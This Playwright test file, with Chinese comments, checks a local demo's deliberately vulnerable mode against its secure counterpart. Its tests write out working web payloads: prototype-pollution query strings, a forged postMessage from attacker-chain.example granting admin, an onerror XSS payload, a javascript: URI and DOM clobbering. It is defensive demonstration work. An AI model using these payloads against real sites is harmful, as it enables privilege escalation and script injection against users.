/**
 * 漏洞对照模式（?mode=vuln）验收：用真实浏览器证明脆弱实现确实可被利用，
 * 与 secure-defense.spec.ts 的全量拦截结果形成「漏洞对照」闭环。
 * 这些测试只在独立的 vuln 页面上下文运行，不影响安全模式验收。
 */
import { test, expect } from '@playwright/test';

const BASE = 'http://localhost:4173';

test.describe('漏洞对照模式 · 单点风险真实复现', () => {
  test('R2+R4 链路A前半：__proto__ 污染来源开关后，伪造消息越权 admin', async ({ page }) => {
    await page.goto(`${BASE}/?mode=vuln&${encodeURIComponent('__proto__[allowAnyOrigin]')}=true`);
    await page.waitForSelector('[data-app-ready]');

    // 原型确实被污染（对照证据）
    expect(await page.evaluate(() => ({} as any).allowAnyOrigin)).toBe('true');

    // 经真实 window message 监听器派发任意 origin 的伪造消息
    await page.evaluate(() => {
      window.dispatchEvent(
        new MessageEvent('message', {
          origin: 'https://attacker-chain.example',
          data: {
            protocol: 'freshmart-esl/v1', type: 'TAG_UPDATE', from: 'child', ts: Date.now(),
            stallId: 'S001', patch: { price: 0.01, note: '污染后篡改' }, role: 'admin',
          },
        }),
      );
    });

    await expect(page.locator('[data-role-badge]')).toHaveText('管理员');
    await expect(page.locator('[data-admin-entry]')).toBeEnabled();
    const state = await page.evaluate(() => (window as any).__DEMO__.getState());
    expect(state.role).toBe('admin');
    expect(state.tag.price).toBe(0.01);

    const logs = await page.evaluate(() => (window as any).__DEMO__.getLogs());
    expect(logs.some((l: any) => l.action === 'exploited' && l.category === 'permission')).toBe(true);
  });

  test('R3 链路B入口：note 参数 XSS 在真实 DOM 执行脚本标记', async ({ page }) => {
    const payload = '<img src=x onerror="window.__CHAIN_B_URL__=1">';
    await page.goto(`${BASE}/?mode=vuln&note=${encodeURIComponent(payload)}`);
    await page.waitForSelector('[data-app-ready]');
    await expect
      .poll(async () => page.evaluate(() => (window as any).__CHAIN_B_URL__), { timeout: 8_000 })
      .toBe(1);
    expect(await page.locator('[data-tag-note] img').count()).toBeGreaterThan(0);
  });

  test('R1 危险协议：漏洞策略直接接受 javascript: 跳转目标（记录对照）', async ({ page }) => {
    await page.goto(`${BASE}/?mode=vuln`);
    await page.waitForSelector('[data-app-ready]');
    const allowed = await page.evaluate(() =>
      (window as any).__DEMO__.demoNavigate('javascript:window.__VULN_NAV__=1'),
    );
    expect(allowed).toBe(true);
    await expect
      .poll(async () => page.evaluate(() => (window as any).__VULN_NAV__), { timeout: 5_000 })
      .toBe(1);
  });
});

test.describe('漏洞对照模式 · 三条组合链路 UI 回放', () => {
  test.beforeEach(async ({ page }) => {
    await page.goto(`${BASE}/?mode=vuln`);
    await page.waitForSelector('[data-app-ready]');
  });

  test('链路 A 回放：污染 → 来源绕过 → admin（裁决为打通）', async ({ page }) => {
    const result = await page.evaluate(async () => (window as any).__DEMO__.runChain('chain-a'));
    expect(result.breached).toBe(true);
    expect(result.role).toBe('admin');
    await expect(page.locator('[data-role-badge]')).toHaveText('管理员');
    await expect(page.locator('[data-exploit-banner="chain-a-priv"]')).toBeVisible();
    await expect(page.locator('[data-chain-verdict="chain-a"]')).toContainText('完整打通');
  });

  test('链路 B 回放：模板 XSS 标记 + alert 对话框 + 触发条', async ({ page }) => {
    const dialogMessages: string[] = [];
    page.on('dialog', async (dialog) => {
      dialogMessages.push(dialog.message());
      await dialog.accept();
    });

    const result = await page.evaluate(async () => (window as any).__DEMO__.runChain('chain-b'));
    expect(result.breached).toBe(true);
    await expect
      .poll(async () => page.evaluate(() => (window as any).__CHAIN_B_XSS__), { timeout: 8_000 })
      .toBe(1);
    await expect(page.locator('[data-xss-fire-marker]')).toBeVisible();
    await expect(page.locator('[data-exploit-banner="chain-b-xss"]')).toBeVisible();
    expect(dialogMessages.some((m) => m.includes('XSS'))).toBe(true);
  });

  test('链路 C 回放：Clobber 劫持 ESL_GLOBAL_CFG → 来源绕过 → admin', async ({ page }) => {
    const result = await page.evaluate(async () => (window as any).__DEMO__.runChain('chain-c'));
    expect(result.breached).toBe(true);
    expect(result.role).toBe('admin');
    const inspect = await page.evaluate(() => (window as any).__DEMO__.inspectPolicy());
    expect(inspect.globalBridgeClobbered).toBe(true);
    expect(inspect.bridgeTag).toBe('FORM');
    await expect(page.locator('[data-exploit-banner="chain-c-clobber"]')).toBeVisible();
    await expect(page.locator('[data-role-badge]')).toHaveText('管理员');
  });

  test('真实跨源攻击站 :4179 经 N02 白名单注入后越权成功（完整真实跨源链）', async ({ page, context }) => {
    await page.goto(
      `${BASE}/?mode=vuln&${encodeURIComponent('security[allowedOrigins][2]')}=${encodeURIComponent('http://localhost:4179')}`,
    );
    await page.waitForSelector('[data-app-ready]');
    const inspect = await page.evaluate(() => (window as any).__DEMO__.inspectPolicy());
    expect(inspect.configAllowlist).toContain('http://localhost:4179');

    await page.locator('[data-tab="lab"]').click();
    const popupPromise = context.waitForEvent('page', { timeout: 10_000 });
    await page.locator('[data-lab-real-attacker]').click();
    const attacker = await popupPromise;
    await attacker.waitForLoadState('domcontentloaded');
    await attacker.waitForSelector('[data-testid="attacker-send"]');
    await attacker.locator('[data-testid="attacker-send"]').click();

    await expect
      .poll(async () => page.evaluate(() => (window as any).__DEMO__.getState().role), { timeout: 12_000 })
      .toBe('admin');
    const logs = await page.evaluate(() => (window as any).__DEMO__.getLogs());
    expect(
      logs.some((l: any) => l.action === 'exploited' && String(l.target).includes('role=admin')),
    ).toBe(true);
    await attacker.close();
  });
});
